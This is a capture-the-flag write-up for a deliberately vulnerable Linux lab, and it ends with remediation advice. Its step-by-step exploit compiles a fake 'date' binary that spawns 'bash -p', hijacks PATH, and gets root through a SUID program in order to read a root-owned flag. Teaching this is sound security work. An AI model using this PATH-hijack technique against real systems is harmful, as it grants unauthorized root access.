# Root-Me — Solution

This guide documents the intended path for completing the Linux privilege escalation challenge.

**Difficulty:** Easy  
**Category:** Linux Privilege Escalation  
**Technique:** SUID + PATH Hijacking

## 1. Initial access

Start the container:

```bash
docker compose run --rm root-me
```

Check the current user:

```bash
id
```

Expected result:

```text
uid=1000(tony) gid=1000(tony) groups=1000(tony)
```

You begin with an unprivileged shell.

## 2. Enumerate SUID binaries

Search the filesystem for SUID executables:

```bash
find / -type f -perm -4000 2>/dev/null
```

Look for the custom binary:

```text
/usr/local/bin/root-me
```

You will get like:

```text
Thu Dec 31 19:41:50 UTC 2026
```

This executes `date`

Inspect its permissions:

```bash
ls -l /usr/local/bin/root-me
```

Expected:

```text
-rwsr-xr-x 1 root root .... /usr/local/bin/root-me
```

The `s` in the owner's execute position indicates the SUID bit.

## 3. Understand the vulnerability

The source code of the vulnerable program contains:

```c
setuid(0);
execvp("date", args);
```

There are two important operations:

- `setuid(0)` changes the process credentials to root.
- `execvp()` searches for the requested executable using the directories in `PATH`.

The program does not specify the absolute path to `date`.

This means a player-controlled executable can take precedence over the system executable when PATH is modified.

## 4. Prepare a malicious executable

Create a directory controlled by the user `tony`:

```bash
mkdir -p /tmp/tony_bin
```

Create a replacement executable source:

```bash
cat > /tmp/date.c <<'EOF'
#include <stdio.h>
#include <unistd.h>

int main(void)
{
    printf("Real UID: %d\n", getuid());
    printf("Effective UID: %d\n", geteuid());

    execl("/bin/bash", "bash", "-p", NULL);

    perror("execl");
    return 1;
}
EOF
```

Compile it:

```bash
gcc /tmp/date.c -o /tmp/tony_bin/date
```

The resulting executable launches a Bash shell while preserving its effective privileges.

## 5. Hijack PATH

Put the player-controlled directory first in PATH:

```bash
export PATH=/tmp/tony_bin:$PATH
```

Verify that the replacement executable is selected:

```bash
command -v date
```

Expected:

```text
/tmp/tony_bin/date
```

## 6. Execute the vulnerable binary

Run:

```bash
/usr/local/bin/root-me
```

The vulnerable binary executes `date` through `execvp()`.

Because the modified PATH places `/tmp/tony_bin` first, your executable is selected instead of the system `date`.

The replacement process inherits the elevated credentials.

It then starts Bash with privileged mode enabled.

## 7. Verify root access

Inside the new shell:

```bash
id
```

Expected:

```text
uid=0(root) gid=1000(tony) groups=1000(tony)
```

The effective UID should be `0`.

Check explicitly:

```bash
id -u
```

Expected:

```text
0
```

## 8. Capture the flag

Read the root-owned flag:

```bash
cat /root/root.txt
```

Expected:

```text
fcksh{root_access_achieved}
```

**Challenge completed.**

## 9. Root cause

The vulnerability is caused by executing an external program using PATH-based lookup from a privileged SUID executable.

The program trusts an environment variable that can be controlled by the invoking user.

## 10. Remediation

To prevent this vulnerability:

1. Use absolute paths when executing external programs.
2. Avoid unnecessary SUID binaries.
3. Sanitize environment variables before executing subprocesses.
4. Drop elevated privileges when they are no longer required.
5. Audit custom privileged executables.

For example, replace:

```c
execvp("date", args);
```

with:

```c
execv("/usr/bin/date", args);
```

This removes PATH-based executable selection.